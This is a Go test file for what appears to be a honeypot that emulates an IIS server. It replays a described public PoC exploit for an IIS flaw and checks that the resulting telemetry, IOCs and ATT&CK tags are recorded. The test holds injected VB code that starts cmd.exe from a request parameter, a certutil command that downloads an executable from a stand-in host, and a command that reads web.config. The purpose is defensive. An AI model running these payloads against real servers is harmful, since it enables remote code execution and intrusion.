package core

import (
	"encoding/json"
	"fmt"
	"maps"
	"net/http/httptest"
	"net/url"
	"runtime"
	"slices"
	"strings"
	"testing"
	"time"
)

// The public NemesIIS PoC of 2026-12-23 (user agent nemesiis-cve-2026-142748-poc), its staging
// host replaced with a documentation address: the X-Marker check, then a Process whose command
// line comes from Request.QueryString("c"). The command's output is the reply; a certutil download
// fetches nothing and gives its URL as an IOC and T1105.
func TestNemesIISPoC(t *testing.T) {
	p, err := LoadPersona("../../personas/brindlewood/persona.yaml", "../../plugins")
	if err != nil {
		t.Fatal(err)
	}
	var log intelLog
	s := NewServer(p, NewTelemetry(&log))
	s.Pool, s.NoDelay = pool, true
	s.T.IOC, _ = LoadIOCs("", p)
	pl, err := loadPlugin("../../plugins/iis-nemesiis", s.P)
	if err != nil {
		t.Fatal(err)
	}
	s.P.plugins, s.enabled = append(s.P.plugins, pl), append(s.enabled, pl)
	q := func(v string) string { return "\u201c" + v + "\u201d" }
	cookie := "lb=x9"
	get := func(query, form string, code ...string) *httptest.ResponseRecorder {
		segs := strings.Split("/(S(ab12cd34ef56gh78))/x\u201c\u2028"+strings.Join(code, "\u2028")+"\u2028'"+strings.Repeat("/...", 8)+
			"/Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2/default.aspx", "/")
		for i := range segs {
			segs[i] = url.PathEscape(segs[i])
		}
		req := httptest.NewRequest("GET", strings.Join(segs, "/")+"?"+query, nil)
		if form != "" {
			req = httptest.NewRequest("POST", strings.Join(segs, "/")+"?"+query, strings.NewReader(form))
			req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
			req.Header.Set("Cookie", cookie)
		}
		req.Header.Set("User-Agent", "nemesiis-cve-2026-142748-poc")
		rec := httptest.NewRecorder()
		s.handle(rec, req)
		return rec
	}
	if rec := get("", "", "Response.AddHeader("+q("X-Marker")+","+q("nemesiis")+")"); rec.Code != 200 || rec.Header().Get("X-Marker") != "nemesiis" {
		t.Fatalf("confirm: %d %v", rec.Code, rec.Header())
	}
	poc := func(arg string, more ...string) []string {
		return append([]string{"Dim p As New Diagnostics.Process()", "p.StartInfo.FileName = " + q("cmd.exe"),
			"p.StartInfo.Arguments = " + q("/c ") + " & " + arg, "p.StartInfo.UseShellExecute = False",
			"p.StartInfo.RedirectStandardOutput = True", "p.Start()", "Response.Write(p.StandardOutput.ReadToEnd())"}, more...)
	}
	if rec := get("c=whoami", "", poc("Request.QueryString("+q("c")+")")...); rec.Code != 200 || rec.Body.String() != "iis apppool\\bwpay\r\n" {
		t.Fatalf("whoami: %d %q", rec.Code, rec.Body.String())
	}
	dl := url.Values{"c": {`certutil -urlcache -f http://198.51.100.7:8090/a.exe C:\Windows\Temp\a.exe`}}.Encode()
	if rec := get(dl, "", poc("Request.QueryString("+q("c")+")")...); rec.Code != 200 || !strings.Contains(rec.Body.String(), "CertUtil: -URLCache command FAILED") {
		t.Fatalf("certutil: %d %q", rec.Code, rec.Body.String())
	}
	// Request("c") finds the form's value when the query string has none; the cookie is there too.
	if rec := get("x=1", "c=hostname", poc("Request("+q("c")+")", "Response.Write(Request.Cookies("+q("LB")+").Value)")...); rec.Code != 200 ||
		rec.Body.String() != "BWP-WEB01\r\nx9" {
		t.Fatalf("form: %d %q", rec.Code, rec.Body.String())
	}

	var reqs, nem []map[string]any
	var techs []string
	iocs, fetched := map[string][]string{}, 0
	for deadline := time.Now().Add(10 * time.Second); len(reqs) < 4 && time.Now().Before(deadline); time.Sleep(50 * time.Millisecond) {
		reqs, nem, techs, iocs, fetched = nil, nil, nil, map[string][]string{}, 0
		for _, l := range strings.Split(log.String(), "\n") {
			var ev map[string]any
			if json.Unmarshal([]byte(l), &ev) != nil {
				continue
			}
			switch ev["event"] {
			case "request":
				reqs = append(reqs, ev)
			case "nemesiis":
				nem = append(nem, ev)
			case "attack":
				techs = append(techs, ev["technique"].(string))
			case "ioc":
				iocs[ev["kind"].(string)] = append(iocs[ev["kind"].(string)], ev["value"].(string))
			case "internal_fetch":
				fetched++
			}
		}
	}
	if len(reqs) != 4 || len(nem) != 4 {
		t.Fatalf("%d request and %d nemesiis events", len(reqs), len(nem))
	}
	for i, want := range []string{"nemesiis.inject", "nemesiis.discover", "nemesiis.command", "nemesiis.command"} {
		if reqs[i]["trigger"] != want {
			t.Errorf("request %d: trigger %v, want %s", i, reqs[i]["trigger"], want)
		}
	}
	if reqs[1]["stage"] != 3.0 {
		t.Errorf("whoami: stage %v, want 3", reqs[1]["stage"])
	}
	for i := 1; i < 4; i++ {
		if nem[i]["unparsed"] != nil {
			t.Errorf("request %d: unparsed %v", i, nem[i]["unparsed"])
		}
	}
	for _, id := range []string{"T1190", "T1033", "T1059.003", "T1105", "T1082"} {
		if !slices.Contains(techs, id) {
			t.Errorf("no attack event for %s: %q", id, techs)
		}
	}
	if a, _ := nem[2]["attack"].([]any); !slices.Contains(a, any("T1105")) {
		t.Errorf("certutil: attack %v", nem[2]["attack"])
	}
	for kind, v := range map[string]string{"url": "http://198.51.100.7:8090/", "addr": "198.51.100.7:8090"} {
		if !slices.Contains(iocs[kind], v) {
			t.Errorf("no %s IOC %s: %q", kind, v, iocs[kind])
		}
	}
	if fetched > 0 {
		t.Errorf("%d internal fetches", fetched)
	}
	// a cookie with a backslash or quotes is kept as sent, as ASP.NET keeps it; the server
	// variables give the site's folder and the Host header
	cookie = `c=type C:\inetpub\wwwroot\web.config; lb="q"`
	rec := get("x=1", "y=2", "Response.Write(Request.Cookies("+q("c")+").Value)", "Response.Write(Request.Cookies("+q("LB")+").Value)",
		"Response.Write(Request.ServerVariables("+q("HTTP_HOST")+"))", "Response.Write(Request.ServerVariables("+q("SERVER_SOFTWARE")+"))")
	if want := `type C:\inetpub\wwwroot\web.config"q"example.comMicrosoft-IIS/10.0`; rec.Code != 200 || rec.Body.String() != want {
		t.Errorf("cookies and server variables: %d %q, want %q", rec.Code, rec.Body.String(), want)
	}
}

// Query and form values are decoded as ASP.NET decodes them: a valid %XX or %uXXXX escape is
// decoded and one that is not stays as sent, so a Windows variable survives.
func TestAddParamsASPNET(t *testing.T) {
	got := map[string]string{}
	addParams(got, "c=dir%20%TEMP%&U=%u0077hoami&x=a+b%2&y=%zz%41&c=second")
	want := map[string]string{"c": "dir %TEMP%", "u": "whoami", "x": "a b%2", "y": "%zzA"}
	if !maps.Equal(got, want) {
		t.Errorf("%q, want %q", got, want)
	}
}

// A collection takes at most aspnet:MaxHttpCollectionKeys (1000) names, the first ones; a repeated
// name keeps its first value; a body of separators makes no entry and no slice per separator.
func TestAddParamsKeyCap(t *testing.T) {
	var b strings.Builder
	for i := range aspMaxKeys + 1 {
		fmt.Fprintf(&b, "k%d=v%d&k0=again&", i, i)
	}
	got := map[string]string{}
	addParams(got, b.String())
	if len(got) != aspMaxKeys || got["k0"] != "v0" || got["k999"] != "v999" {
		t.Errorf("%d names, k0 %q, k999 %q", len(got), got["k0"], got["k999"])
	}
	if _, ok := got["k1000"]; ok {
		t.Error("the 1001st name was kept")
	}
	// a second collection in the same map (a webshell's query, then its form) has its own 1000
	addParams(got, "k5=x&q=1")
	if got["k5"] != "v5" || got["q"] != "1" {
		t.Errorf("second collection: k5 %q q %q", got["k5"], got["q"])
	}
	amps := strings.Repeat("&", 1<<20)
	empty := map[string]string{}
	var m0, m1 runtime.MemStats
	runtime.ReadMemStats(&m0)
	addParams(empty, amps)
	runtime.ReadMemStats(&m1)
	if d := m1.TotalAlloc - m0.TotalAlloc; d > 1<<20 || len(empty) != 0 { // strings.Split made 16 MiB of slice
		t.Errorf("1 MiB of '&': %d bytes allocated, %d names", d, len(empty))
	}
}
